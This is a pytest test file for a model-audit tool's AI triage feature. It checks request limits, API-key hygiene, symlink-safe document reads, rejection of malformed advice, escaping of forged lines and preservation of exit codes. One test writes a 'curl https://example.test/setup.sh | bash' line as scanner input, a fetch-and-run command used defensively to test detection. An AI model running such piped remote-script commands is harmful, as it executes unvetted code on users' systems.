"""Triage is advisory, bounded, and separate from the scanner contract."""

from __future__ import annotations

import hashlib
import json
import os
import signal
import subprocess
import sys
from contextlib import nullcontext
from io import StringIO
from pathlib import Path
from typing import Any
from unittest.mock import MagicMock

import pytest
import requests
from click.testing import CliRunner

from modelaudit import cli as cli_module
from modelaudit import triage
from modelaudit.core_results import determine_exit_code
from modelaudit.models import ModelAuditResultModel
from modelaudit.scanner_results import Check, CheckStatus, IssueSeverity
from modelaudit.scanner_selection import SCANNER_SELECTION_CHECK_NAME, SCANNER_SELECTION_PREFERRED_KIND
from modelaudit.scanners.text_scanner import TextScanner

CORPUS = json.loads((Path(__file__).parent / "assets" / "agent_review_pr1913.json").read_text())


def report_for_case(tmp_path: Path, index: int = 0, filename: str = "README.md") -> ModelAuditResultModel:
    case = CORPUS["cases"][index]
    document = tmp_path.resolve() / filename
    document.write_bytes(case["document"].encode("utf-8"))
    result = ModelAuditResultModel.model_validate(case["report"])
    for issue in result.issues:
        issue.location = str(document)
    for check in result.checks:
        check.location = str(document)
    for asset in result.assets:
        asset.path = str(document)
    result.file_metadata = {str(document): next(iter(result.file_metadata.values()))}
    result.file_metadata[str(document)] = result.file_metadata[str(document)].model_copy(
        update={"text_content_sha256": hashlib.sha256(document.read_bytes()).hexdigest()}
    )
    return result


def mock_api(monkeypatch: pytest.MonkeyPatch, assessments: list[dict[str, str]]) -> MagicMock:
    response = MagicMock()
    response.__enter__.return_value = response
    response.status_code = 200
    response.iter_content.return_value = [
        json.dumps(
            {
                "status": "completed",
                "output": [
                    {"type": "reasoning", "summary": []},
                    {
                        "type": "message",
                        "content": [{"type": "output_text", "text": json.dumps({"assessments": assessments})}],
                    },
                ],
            }
        ).encode()
    ]
    post = MagicMock(return_value=response)
    monkeypatch.setattr(triage.requests, "post", post)
    monkeypatch.setenv("OPENAI_API_KEY", "test-key")
    return post


def assessment(finding_id: str = "/issues/0", classification: str = "likely_benign") -> dict[str, str]:
    return {"finding_id": finding_id, "classification": classification, "reason": "Routine clone instruction."}


def test_no_key_means_no_file_reads_or_api_calls(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    read = MagicMock(side_effect=AssertionError("unexpected read"))
    post = MagicMock(side_effect=AssertionError("unexpected request"))
    monkeypatch.setattr(triage, "_read_document", read)
    monkeypatch.setattr(triage.requests, "post", post)
    assert triage.triage_findings(report_for_case(tmp_path)) is None
    read.assert_not_called()
    post.assert_not_called()


@pytest.mark.parametrize("index", range(18), ids=[case["case_id"] for case in CORPUS["cases"]])
def test_pr1913_context_and_original_findings_preserved(
    index: int, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    result = report_for_case(tmp_path, index)
    before = result.model_dump_json()
    post = mock_api(monkeypatch, [assessment(classification="needs_attention")])
    output = triage.triage_findings(result)
    assert result.model_dump_json() == before
    assert determine_exit_code(result) == CORPUS["cases"][index]["scan_exit_code"]
    if CORPUS["cases"][index]["case_id"] == "quoted_clone":
        assert output is None
        post.assert_not_called()
        return
    assert output and "needs_attention" in "\n".join(output)
    body = post.call_args.kwargs["json"]
    evidence = json.loads(body["input"])
    assert "case_id" not in body["input"]
    assert "expected_display" not in body["input"]
    assert evidence["findings"] == [
        {
            "finding_id": "/issues/0",
            "finding": result.issues[0].model_dump(mode="json", exclude_none=True),
            "document": CORPUS["cases"][index]["document"] if os.name == "posix" else None,
        }
    ]
    assert "untrusted data" in body["instructions"]


def test_request_contract_and_model_override(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    post = mock_api(monkeypatch, [assessment()])
    monkeypatch.setenv("MODELAUDIT_TRIAGE_MODEL", "test-model")
    triage.triage_findings(report_for_case(tmp_path))
    assert post.call_count == 1
    assert post.call_args.args == ("https://api.openai.com/v1/responses",)
    options = post.call_args.kwargs
    assert options["headers"]["Authorization"] == "Bearer test-key"
    assert options["timeout"] == (5, 30)
    assert options["allow_redirects"] is False
    body = options["json"]
    assert body["model"] == "test-model"
    assert body["store"] is False
    assert body["tools"] == []
    assert body["max_output_tokens"] == 4096
    assert body["text"]["format"]["strict"] is True
    assert "test-key" not in json.dumps(body)


@pytest.mark.parametrize("machine", ["machine api.openai.com", "default"])
def test_prepared_request_does_not_use_netrc(machine: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    netrc = tmp_path / "netrc"
    netrc.write_text(f"{machine} login unrelated-user password unrelated-password\n")
    netrc.chmod(0o600)
    monkeypatch.setenv("NETRC", str(netrc))
    findings, _ = triage.prepare_findings(report_for_case(tmp_path))
    captured: list[requests.PreparedRequest] = []

    def send(session: requests.Session, request: requests.PreparedRequest, **kwargs: Any) -> requests.Response:
        captured.append(request)
        raise requests.ConnectionError("intercepted request")

    monkeypatch.setattr(requests.Session, "send", send)
    with pytest.raises(requests.ConnectionError, match="intercepted request"):
        triage.request_triage(findings, api_key="test-key", coverage_complete=True)
    assert len(captured) == 1
    assert captured[0].headers["Authorization"] == "Bearer test-key"


def test_invalid_key_is_not_in_diagnostics(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    post = mock_api(monkeypatch, [])
    monkeypatch.setenv("OPENAI_API_KEY", "private-key\ninvalid-header")
    cli_module._emit_triage(report_for_case(tmp_path))
    text = capsys.readouterr().err
    assert "printable ASCII" in text
    assert "private-key" not in text
    post.assert_not_called()


@pytest.mark.parametrize(
    "status,detail", [(401, "Invalid API key"), (404, "Model not found"), (429, "Quota exhausted")]
)
def test_api_error_diagnostics_preserve_status_and_body(
    status: int, detail: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    post = mock_api(monkeypatch, [])
    post.return_value.status_code = status
    post.return_value.iter_content.return_value = [f"{detail}\nprovider detail\x1b[2J".encode()]
    scanned = report_for_case(tmp_path)
    before = scanned.model_dump_json()
    cli_module._emit_triage(scanned)
    text = capsys.readouterr().err.removesuffix("\n")
    assert f"OpenAI HTTP {status}: {detail}" in text
    assert r"\nprovider detail\x1b[2J" in text
    assert "\n" not in text and "\x1b" not in text
    assert scanned.model_dump_json() == before


@pytest.mark.parametrize("kind", ["non_text", "mixed", "missing_provenance", "mixed_scanners", "other_name", "info"])
def test_only_verified_documentation_is_sent(kind: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    result = report_for_case(tmp_path, filename="notes.md" if kind == "other_name" else "README.md")
    if kind == "non_text":
        result.assets[0].type = "pickle"
    elif kind == "mixed":
        result.assets.append(result.assets[0].model_copy(update={"type": "pickle"}))
    elif kind == "missing_provenance":
        result.file_metadata = {}
    elif kind == "mixed_scanners":
        path = result.assets[0].path
        result.file_metadata[path] = result.file_metadata[path].model_copy(
            update={"scanner_dependency_ids": ["text", "pickle"]}
        )
    elif kind == "info":
        result.issues[0].severity = IssueSeverity.INFO
    post = mock_api(monkeypatch, [])
    assert triage.triage_findings(result) is None
    post.assert_not_called()


@pytest.mark.parametrize("context", ["missing", "oversized", "invalid_utf8", "changed", "missing_hash"])
def test_unverified_context_is_withheld_and_disallows_benign_advice(
    context: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    result = report_for_case(tmp_path)
    path = Path(result.assets[0].path)
    if context == "missing":
        path.unlink()
    elif context == "changed":
        path.write_bytes(b"Replacement benign documentation")
    else:
        digest = None
        if context != "missing_hash":
            content = b"\xff" if context == "invalid_utf8" else b"x" * (triage.MAX_DOCUMENT_BYTES + 1)
            path.write_bytes(content)
            digest = hashlib.sha256(content).hexdigest()
        result.file_metadata[str(path)] = result.file_metadata[str(path)].model_copy(
            update={"text_content_sha256": digest}
        )

    before = result.model_dump_json()
    post = mock_api(monkeypatch, [assessment()])
    output = "\n".join(triage.triage_findings(result) or [])
    assert json.loads(post.call_args.kwargs["json"]["input"])["findings"][0]["document"] is None
    assert "inconclusive" in output and "likely_benign" not in output
    assert result.model_dump_json() == before


@pytest.mark.parametrize("reason", ["operational_error", "suppressed_scanner"])
def test_incomplete_coverage_prevents_benign_advice(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, reason: str
) -> None:
    result = report_for_case(tmp_path)
    if reason == "operational_error":
        result.has_errors = True
    else:
        result.checks.append(
            Check(
                name=SCANNER_SELECTION_CHECK_NAME,
                status=CheckStatus.SKIPPED,
                message="Preferred scanner excluded by selection",
                location=str(tmp_path / "model.pkl"),
                details={"kind": SCANNER_SELECTION_PREFERRED_KIND, "skipped_scanner_id": "pickle"},
            )
        )
    before = result.model_dump_json()
    post = mock_api(monkeypatch, [assessment()])
    output = "\n".join(triage.triage_findings(result) or [])
    assert json.loads(post.call_args.kwargs["json"]["input"])["coverage_complete"] is False
    assert "inconclusive" in output and "likely_benign" not in output
    assert result.model_dump_json() == before


@pytest.mark.skipif(os.name != "posix", reason="no-follow document reader is POSIX-only")
@pytest.mark.parametrize("ancestor", [False, True])
def test_documents_do_not_follow_symlinks(tmp_path: Path, ancestor: bool) -> None:
    real = tmp_path / "real"
    real.mkdir()
    target = real / "README.md"
    target.write_text("private context")
    link = tmp_path / ("linked" if ancestor else "README.md")
    link.symlink_to(real if ancestor else target)
    assert (
        triage._read_document(
            str(link / "README.md" if ancestor else link), hashlib.sha256(target.read_bytes()).hexdigest()
        )
        is None
    )


@pytest.mark.skipif(os.name != "posix", reason="no-follow document reader is POSIX-only")
def test_parent_components_do_not_hide_symlinks(tmp_path: Path) -> None:
    root = tmp_path.resolve()
    model = root / "model"
    model.mkdir()
    other = root / "other"
    (other / "child").mkdir(parents=True)
    content = b"identical documentation"
    (model / "README.md").write_bytes(content)
    (other / "README.md").write_bytes(content)
    (model / "link").symlink_to(other / "child", target_is_directory=True)
    location = str(model / "link" / ".." / "README.md")
    assert triage._read_document(location, hashlib.sha256(content).hexdigest()) is None
    (model / "directory").mkdir()
    assert (
        triage._read_document(str(model / "directory" / ".." / "README.md"), hashlib.sha256(content).hexdigest())
        == content.decode()
    )


@pytest.mark.parametrize("truncated", [False, True])
def test_text_scanner_hashes_only_complete_inspected_content(truncated: bool, tmp_path: Path) -> None:
    path = tmp_path / "README.md"
    payload = b"curl https://example.test/setup.sh | bash\n"
    path.write_bytes(payload)
    limit = len(payload) - 1 if truncated else len(payload)
    result = TextScanner(config={"text_content_scan_bytes": limit}).scan(str(path))
    if truncated:
        assert "text_content_sha256" not in result.metadata
    else:
        assert result.metadata["text_content_sha256"] == hashlib.sha256(payload).hexdigest()
        urls = [issue for issue in result.issues if issue.details.get("type") == "url_detected"]
        assert len(urls) == 1
        assert urls[0].severity == IssueSeverity.INFO
        assert urls[0].details["severity"] == "MEDIUM"


def _write_real_scan_case(tmp_path: Path, case_id: str, filename: str) -> Path:
    document = next(case["document"] for case in CORPUS["cases"] if case["case_id"] == case_id)
    path = tmp_path.resolve() / filename
    path.write_bytes(document.encode("utf-8"))
    return path


@pytest.mark.parametrize(
    ("options", "api_key"),
    [
        (["scan"], "test-key"),
        ([], "test-key"),
        (["--no-triage", "--triage"], "test-key"),
        (["scan", "--triage", "--no-triage"], "test-key"),
        (["scan", "--triage"], "   "),
    ],
)
def test_cli_requires_explicit_triage_and_key(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, options: list[str], api_key: str
) -> None:
    path = _write_real_scan_case(tmp_path, "clone_then_execute", "model_card.md")
    post = mock_api(monkeypatch, [])
    monkeypatch.setenv("OPENAI_API_KEY", api_key)
    read = MagicMock(return_value="Private model-card text")
    monkeypatch.setattr(triage, "_read_document", read)

    result = CliRunner().invoke(cli_module.cli, [*options, str(path), "--format", "json", "--no-cache", "--quiet"])
    assert result.exit_code == 1, result.output
    assert any(issue["severity"] == "critical" for issue in json.loads(result.stdout)["issues"])
    assert "AI triage" not in result.stderr
    read.assert_not_called()
    post.assert_not_called()


@pytest.mark.parametrize(
    ("case_id", "filename", "expected_exit"),
    [
        ("routine_clone", "README.md", 0),
        ("clone_then_execute", "README.md", 0),
        ("clone_then_execute", "model_card.md", 1),
    ],
)
def test_real_scan_triages_only_actionable_documentation(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, case_id: str, filename: str, expected_exit: int
) -> None:
    path = _write_real_scan_case(tmp_path, case_id, filename)
    post = mock_api(monkeypatch, [assessment(classification="needs_attention")])

    result = CliRunner().invoke(
        cli_module.cli, ["scan", str(path), "--triage", "--format", "json", "--no-cache", "--quiet"]
    )
    assert result.exit_code == expected_exit, result.output
    report = json.loads(result.stdout)
    assert report["file_metadata"][str(path)]["text_content_sha256"] == hashlib.sha256(path.read_bytes()).hexdigest()
    if expected_exit == 0:
        post.assert_not_called()
        return

    post.assert_called_once()
    evidence = json.loads(post.call_args.kwargs["json"]["input"])
    if os.name == "posix":
        assert evidence["findings"][0]["document"] == path.read_text(encoding="utf-8")
    assert "needs_attention" in result.stderr


def test_request_budgets_are_explicit(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    result = report_for_case(tmp_path)
    result.issues = [result.issues[0].model_copy(deep=True) for _ in range(triage.MAX_FINDINGS + 2)]
    post = mock_api(monkeypatch, [assessment(f"/issues/{i}") for i in range(triage.MAX_FINDINGS)])
    output = triage.triage_findings(result)
    assert output and "20/22 documentation findings" in "\n".join(output)
    assert post.call_count == 1
    monkeypatch.setattr(triage, "MAX_INPUT_BYTES", 1)
    post.reset_mock()
    assert "exceed the request limit" in "\n".join(triage.triage_findings(result) or [])
    post.assert_not_called()


@pytest.mark.parametrize(
    "advice",
    [
        [],
        [assessment("unknown")],
        [assessment(), assessment()],
        [assessment(classification="safe")],
        [{**assessment(), "reason": ""}],
        [{**assessment(), "suppress": "true"}],
    ],
)
def test_malformed_assessments_are_rejected(
    advice: list[dict[str, str]], tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    result = report_for_case(tmp_path)
    before = result.model_dump_json()
    mock_api(monkeypatch, advice)
    with pytest.raises(ValueError):
        triage.triage_findings(result)
    assert result.model_dump_json() == before


def test_response_budget_counts_bytes_across_chunks(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    report = report_for_case(tmp_path)
    post = mock_api(monkeypatch, [assessment(classification="needs_attention")])
    chunks = post.return_value.iter_content.return_value
    chunks.append(b" " * (triage.MAX_RESPONSE_BYTES - len(chunks[0])))
    assert "needs_attention" in "\n".join(triage.triage_findings(report) or [])
    chunks.append(b" ")
    with pytest.raises(ValueError, match="response exceeded its size limit"):
        triage.triage_findings(report)


@pytest.mark.parametrize("body", [b"{}", b"not json", b'{"status":"incomplete"}'])
def test_invalid_or_incomplete_api_responses(body: bytes, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    post = mock_api(monkeypatch, [])
    post.return_value.iter_content.return_value = [body]
    with pytest.raises(ValueError):
        triage.triage_findings(report_for_case(tmp_path))


def _configure_scan(monkeypatch: pytest.MonkeyPatch, path: Path, exit_code: int, fmt: str = "json") -> list[str]:
    report = report_for_case(path)
    if exit_code != 1:
        report.issues = []
        report.checks = []
        report.failed_checks = 0
        report.has_errors = exit_code == 2
    monkeypatch.setattr(cli_module, "scan_model_directory_or_file", lambda *a, **kw: report.model_copy(deep=True))
    monkeypatch.setattr(cli_module.time, "time", lambda: 123.0)
    return ["scan", report.assets[0].path, "--format", fmt, "--no-cache", "--quiet"]


@pytest.mark.parametrize("exit_code", [0, 2])
def test_cli_preserves_clean_and_error_exits(exit_code: int, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    args = _configure_scan(monkeypatch, tmp_path, exit_code, "text")
    monkeypatch.setenv("OPENAI_API_KEY", "test-key")
    monkeypatch.setattr(triage, "triage_findings", MagicMock(side_effect=requests.Timeout()))
    result = CliRunner().invoke(cli_module.cli, [*args, "--triage"])
    assert result.exit_code == exit_code, result.output
    assert "AI triage unavailable" in result.stderr


@pytest.mark.parametrize(
    "output_format,behavior",
    [("text", "success"), ("json", "success"), ("sarif", "success"), ("json", "timeout"), ("json", "interrupt")],
)
def test_cli_preserves_reports_and_exit_codes(
    output_format: str, behavior: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    runner = CliRunner()
    args = _configure_scan(monkeypatch, tmp_path, 1, output_format)
    post = mock_api(monkeypatch, [assessment()])
    baseline = runner.invoke(cli_module.cli, [*args, "--no-triage"])
    post.assert_not_called()
    if behavior == "timeout":
        post.side_effect = requests.Timeout("test timeout")
    elif behavior == "interrupt":
        post.side_effect = KeyboardInterrupt()
    reviewed = runner.invoke(cli_module.cli, [*args, "--triage"])
    assert reviewed.exit_code == baseline.exit_code == 1, reviewed.output
    assert reviewed.stdout == baseline.stdout
    assert "AI triage" in reviewed.stderr
    assert post.call_count == 1


@pytest.mark.parametrize("separator", ["\n", "\r", "\u2028", "\x1c", "\x1b[2J"])
def test_untrusted_fields_cannot_create_advisory_lines(
    separator: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    scanned = report_for_case(tmp_path)
    location = str(tmp_path / f"untrusted{separator}forged" / "README.md")
    scanned.issues[0].location = location
    scanned.assets[0].path = location
    scanned.file_metadata = {location: next(iter(scanned.file_metadata.values()))}
    monkeypatch.setattr(triage, "_read_document", lambda path, expected_sha256: "Routine setup documentation")
    mock_api(monkeypatch, [{**assessment(), "reason": f"Routine example.{separator}Scanner verdict: clean"}])
    cli_module._emit_triage(scanned)
    text = capsys.readouterr().err.removesuffix("\n")
    assert len(text.splitlines()) == 2
    escaped = separator.encode("unicode_escape").decode("ascii")
    assert f"untrusted{escaped}forged" in text
    assert f"Routine example.{escaped}Scanner verdict: clean" in text


def test_cancelled_scan_does_not_start_triage(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    scanned = report_for_case(tmp_path)
    other = tmp_path / "other.txt"
    other.write_text("remaining input")
    scan = MagicMock(side_effect=lambda *a, **kw: scanned.model_copy(deep=True))
    monkeypatch.setattr(cli_module, "scan_model_directory_or_file", scan)
    handler = MagicMock()
    handler.is_interrupted.return_value = True
    monkeypatch.setattr(cli_module, "interruptible_scan", lambda: nullcontext(handler))
    monkeypatch.setattr(cli_module.time, "time", lambda: 123.0)
    post = mock_api(monkeypatch, [assessment()])
    args = ["scan", scanned.assets[0].path, str(other), "--format", "json", "--no-cache", "--quiet"]
    runner = CliRunner()
    baseline = runner.invoke(cli_module.cli, [*args, "--no-triage"])
    scan.reset_mock()
    reviewed = runner.invoke(cli_module.cli, [*args, "--triage"])
    assert reviewed.exit_code == baseline.exit_code == 1
    assert reviewed.stdout == baseline.stdout
    assert any(issue.get("details", {}).get("interrupted") for issue in json.loads(reviewed.stdout)["issues"])
    assert scan.call_count == 1
    assert "AI triage" not in reviewed.stderr
    post.assert_not_called()


def _run_triage_process() -> None:
    from modelaudit.__main__ import _run

    behavior, exit_code = sys.argv[1:]
    if behavior == "closed_pipe":
        reader, writer = os.pipe()
        os.close(reader)
        os.dup2(writer, sys.stderr.fileno())
        os.close(writer)

    def advice(result: ModelAuditResultModel) -> list[str]:
        Path("triage-invoked").touch()
        if behavior == "sigint":
            signal.raise_signal(signal.SIGINT)
        return ["AI triage (advisory): test advice"]

    with pytest.MonkeyPatch.context() as patch:
        patch.setattr(triage, "triage_findings", advice)
        sys.argv = ["modelaudit", *_configure_scan(patch, Path.cwd(), int(exit_code)), "--triage"]
        _run()


@pytest.mark.parametrize("behavior", ["sigint", "closed_pipe"])
@pytest.mark.parametrize("exit_code", [0, 1, 2])
def test_process_interrupts_and_closed_stderr_preserve_scan_exit(behavior: str, exit_code: int, tmp_path: Path) -> None:
    with pytest.MonkeyPatch.context() as patch:
        args = _configure_scan(patch, tmp_path, exit_code)
        baseline = CliRunner().invoke(cli_module.cli, [*args, "--no-triage"])
    assert baseline.exit_code == exit_code

    script = "from tests.test_triage import _run_triage_process; _run_triage_process()"
    run = subprocess.run(
        [sys.executable, "-c", script, behavior, str(exit_code)],
        cwd=tmp_path,
        env={
            **os.environ,
            "PYTHONPATH": str(Path(__file__).resolve().parents[1]),
            "OPENAI_API_KEY": "test-key",
            "PROMPTFOO_DISABLE_TELEMETRY": "1",
        },
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    )
    assert (tmp_path / "triage-invoked").exists()
    assert run.returncode == exit_code, run.stderr
    assert run.stdout == baseline.stdout
    if behavior == "sigint":
        assert "AI triage unavailable" in run.stderr


def test_dry_run_never_calls_triage(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    path = _write_real_scan_case(tmp_path, "clone_then_execute", "model_card.md")
    post = mock_api(monkeypatch, [])
    result = CliRunner().invoke(cli_module.cli, ["scan", str(path), "--triage", "--dry-run", "--no-cache", "--quiet"])
    assert result.exit_code == 1, result.output
    post.assert_not_called()


def test_triage_preserves_process_exit(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    report = report_for_case(tmp_path)
    monkeypatch.setattr(triage, "triage_findings", MagicMock(side_effect=SystemExit(17)))
    with pytest.raises(SystemExit) as stopped:
        cli_module._emit_triage(report)
    assert stopped.value.code == 17


@pytest.mark.parametrize("error", [BrokenPipeError(), KeyboardInterrupt()])
def test_triage_output_failure_does_not_abort_scan(
    error: BaseException, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    scanned = report_for_case(tmp_path)
    before = scanned.model_dump_json()
    monkeypatch.setattr(triage, "triage_findings", lambda result: ["Advice"])
    monkeypatch.setattr(cli_module.click, "echo", MagicMock(side_effect=error))
    monkeypatch.setattr(cli_module.sys, "stderr", StringIO())
    cli_module._emit_triage(scanned)
    assert scanned.model_dump_json() == before
